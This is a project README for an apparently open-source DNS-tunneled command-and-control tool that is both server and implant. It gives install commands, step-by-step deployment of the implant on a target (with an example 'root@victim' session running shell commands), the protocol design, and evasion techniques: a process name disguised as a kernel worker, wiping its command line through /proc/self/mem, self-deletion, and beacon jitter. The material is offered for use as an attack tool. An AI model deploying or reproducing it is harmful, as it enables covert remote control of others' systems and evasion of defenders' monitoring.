<div align="center">

<br>

```
 ___  _____ __  __
 __ \/ / _ \\ \/ /
  \_  /  __/ >  < 
   /_/\___/ /_/\_\
```

**DNS-tunneled C2. Single binary. Zero dependencies.**

ECDH key exchange · AES-256-GCM · process masquerade · self-destruct

One binary is both server and implant. All traffic looks like DNS.

<br>

[![Release](https://img.shields.io/github/v/release/deadwir3/vex?style=flat-square&color=white&labelColor=black)](https://github.com/deadwir3/vex/releases)
[![Go](https://img.shields.io/badge/Go-1.27-black?style=flat-square&labelColor=black)](https://go.dev)
[![License](https://img.shields.io/github/license/deadwir3/vex?style=flat-square&color=white&labelColor=black)](LICENSE)

</div>

---

### What it does

Command and control over DNS. The implant beacons by making DNS queries. The server responds with commands hidden in TXT records. To any network monitor, it's just DNS traffic.

```
[your server]  ◄──── DNS TXT queries ────►  [implant on target]
                     looks like normal DNS
```

One binary does both jobs. `vex -mode serve` runs the C2 server. `vex -mode agent` runs the implant. Same stealth suite as [ashscan](https://github.com/deadwir3/ashscan).

### Features

**Communication**
- All traffic over DNS (TXT records) — DNS is almost never blocked
- ECDH P-256 key exchange per session — no pre-shared keys
- AES-256-GCM encryption on all payloads
- Configurable beacon interval with random jitter
- Chunked output for large command results

**Server**
- Authoritative DNS listener
- Multi-session management
- Interactive console with session selection
- Real-time output display

**Implant**
- Shell command execution
- System info gathering (hostname, user, OS, arch)
- Dynamic sleep interval (`sleep 30s` command)
- Remote kill (`die` command)
- Automatic reconnection on failure

**Evasion**
- Process masquerade via `prctl(PR_SET_NAME)` — appears as kernel worker
- Command line wipe via `/proc/self/mem` stack overwrite
- Self-delete after exit (`-burn`)
- Zero disk artifacts — commands execute in memory
- DNS traffic blends with legitimate queries

---

### Install

**Binary**

```bash
curl -sL https://github.com/deadwir3/vex/releases/latest/download/vex_linux_amd64.tar.gz | tar xz
chmod +x vex
```

**From source**

```bash
go install github.com/deadwir3/vex@latest
```

---

### Usage

**1. Start the server**

Point your domain's NS record to your server, then:

```bash
sudo vex -mode serve -domain c2.example.com -addr 0.0.0.0:53
```

**2. Deploy the implant**

```bash
# Direct connection to server
sudo vex -mode agent -domain c2.example.com -addr <server-ip>:53 -interval 5s -jitter 2s

# Fire and forget
sudo vex -mode agent -domain c2.example.com -addr <server-ip>:53 -burn
```

**3. Interact**

```
vex > sessions
  * a1b2c3d4  192.168.1.100  root@victim  linux/amd64  3s ago

vex > use a1b2
vex [a1b2c3d4] > id
[*] queued
[a1b2c3d4] uid=0(root) gid=0(root) groups=0(root)

vex [a1b2c3d4] > cat /etc/hostname
[*] queued
[a1b2c3d4] victim

vex [a1b2c3d4] > sleep 30s
vex [a1b2c3d4] > die
```

### Server commands

```
sessions / ls     list connected agents
use <id-prefix>   select a session
back              deselect session
info              show agent system info
exit / quit       shutdown server
<anything else>   queue as shell command for active session
```

### Flags

```
-mode string       serve or agent
-domain string     C2 domain
-addr string       listen addr (server) or server addr (agent)
-interval dur      beacon interval (default 5s)
-jitter dur        max random jitter (default 2s)
-burn              self-delete after exit
```

---

### Protocol

```
                    ┌─────────────┐
  ┌─────────┐      │  DNS Query   │      ┌──────────┐
  │  Agent   │─────►│  TXT type    │─────►│  Server  │
  │          │◄─────│  TXT answer  │◄─────│          │
  └─────────┘      └─────────────┘      └──────────┘

  Registration:
    Agent  → server:  ECDH public key in subdomain labels
    Server → agent:   ECDH public key in TXT record
    Both derive AES-256-GCM key from shared secret

  Beacon:
    Agent  → server:  encrypted nonce in subdomain
    Server → agent:   encrypted command in TXT (or NOP)

  Output:
    Agent  → server:  encrypted chunked output in subdomain
    Server → agent:   ACK in TXT
```

All data is base32-encoded for DNS label safety. Payloads encrypted with AES-256-GCM. Keys ephemeral per session.

---

### How it hides

| Technique | Detail |
|:----------|:-------|
| DNS channel | All traffic is DNS queries/responses — blends with legitimate traffic |
| Encryption | ECDH + AES-256-GCM — payload inspection shows nothing |
| Process name | `[kworker/u8:3-events_unbound]` via `prctl` |
| Command line | Wiped in stack memory via `/proc/self/mem` |
| Self-destruct | `-burn` removes binary from disk |
| No disk I/O | Commands execute in memory, results return over DNS |
| Jitter | Randomized beacon intervals defeat traffic pattern analysis |

---

### Comparison

| | vex | Sliver | Havoc | Cobalt Strike |
|:--|:--:|:--:|:--:|:--:|
| DNS C2 | only channel | one of many | no | one of many |
| Zero dependencies | yes | no | no | no |
| Single binary (server + agent) | yes | no | no | no |
| Setup complexity | one command | team server + config | server + UI | license + team server |
| Process masquerade | yes | yes | yes | yes |
| Self-destruct | yes | no | no | no |
| Cmdline wipe | yes | no | no | no |
| Open source | yes | yes | yes | no ($3,500/yr) |
| Lines of code | ~600 | ~200k | ~100k | closed |

Vex is a scalpel. Sliver is a helicopter. Different tools for different jobs.

---

### License

[MIT](LICENSE)
